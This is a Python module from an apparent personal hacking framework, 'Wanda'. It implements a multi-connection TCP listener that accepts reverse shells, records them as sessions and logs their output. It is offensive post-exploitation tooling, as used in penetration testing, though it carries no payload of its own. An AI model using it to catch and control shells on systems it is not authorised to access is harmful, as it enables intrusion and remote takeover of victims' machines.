# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/listener_tcp.py — REPLACE. Multi-session, daemon-friendly, better logging.
import socket
import threading
import time
import json
import os
from datetime import datetime

from core.colors import emit, C

MODULE_INFO = {
    "name": "listener_tcp",
    "category": "session",
    "description": "TCP listener — registers reverse shells as sessions (multi-conn)",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "LPORT": "4444",
    "LHOST": "0.0.0.0",
    "TIMEOUT": "300",
    "MAX_CONNS": "1",
    "SESSION_PREFIX": "s",
}
REQUIRED = ["LPORT"]


def _save_session(sdir, sid, info):
    with open(f"{sdir}/{sid}.json", "w") as f:
        json.dump(info, f, indent=2)


def _reader(conn, sdir, sid):
    outpath = f"{sdir}/{sid}.out"
    with open(outpath, "ab") as out:
        while True:
            try:
                data = conn.recv(4096)
            except socket.timeout:
                continue
            except Exception:
                break
            if not data:
                break
            out.write(data)
            out.flush()
    emit(f"[*] session {sid} closed by remote")


def run(options, findings=None):
    lport = int(options["LPORT"])
    lhost = options["LHOST"]
    timeout = int(options.get("TIMEOUT", "300"))
    max_conns = max(1, int(options.get("MAX_CONNS", "1")))
    prefix = options.get("SESSION_PREFIX", "s")

    ws = findings.workspace if findings else "default"
    sdir = f"workspaces/{ws}/sessions"
    os.makedirs(sdir, exist_ok=True)

    emit(f"[*] listening on {lhost}:{lport}  (timeout {timeout}s, max {max_conns})")

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.settimeout(timeout)
    try:
        srv.bind((lhost, lport))
        srv.listen(max_conns)
    except Exception as e:
        emit(f"[!] bind failed {lhost}:{lport} → {e}")
        return

    conns = 0
    deadline = time.time() + timeout
    threads = []

    while conns < max_conns and time.time() < deadline:
        try:
            srv.settimeout(max(1, deadline - time.time()))
            conn, addr = srv.accept()
        except socket.timeout:
            emit(f"[-] timeout — no connection within {timeout}s")
            break
        except KeyboardInterrupt:
            emit("\n[!] interrupted")
            break
        except Exception as e:
            emit(f"[!] accept error: {e}")
            break

        conns += 1
        emit(f"[+] connection #{conns} from {addr[0]}:{addr[1]}")
        conn.settimeout(2.0)

        sid = datetime.now().strftime(f"{prefix}%Y%m%d_%H%M%S")
        if conns > 1:
            sid += f"_{conns}"

        info = {
            "id": sid,
            "kind": "reverse_shell",
            "target": f"{addr[0]}:{addr[1]}",
            "listener": f"{lhost}:{lport}",
            "opened": datetime.now().isoformat(timespec="seconds"),
            "shell_type": "tcp",
            "conn_index": conns,
        }
        _save_session(sdir, sid, info)
        emit(f"[+] session saved: {sid}")

        t = threading.Thread(target=_reader, args=(conn, sdir, sid), daemon=True)
        t.start()
        threads.append((t, conn, sid))

        if findings:
            findings.add_vuln({
                "type": "session_opened",
                "detail": f"session {sid} from {addr[0]}:{addr[1]}",
                "url": f"{addr[0]}:{addr[1]}",
            }, severity="HIGH")

    if conns == 0:
        try:
            srv.close()
        except Exception:
            pass
        emit("[*] listener closed — no connections")
        return

    emit(f"[*] {conns} session(s) active. Ctrl+C to stop listening.")
    emit("[*] from wanda prompt: sessions list | quick session_cmd x SESSION_ID=<id> COMMAND=whoami")

    try:
        while any(t.is_alive() for t, _, _ in threads):
            time.sleep(1)
    except KeyboardInterrupt:
        emit("\n[*] stopping listener")

    try:
        srv.close()
        for _, c, _ in threads:
            try:
                c.close()
            except Exception:
                pass
    except Exception:
        pass

    emit(f"[*] listener done — {conns} session(s) handled")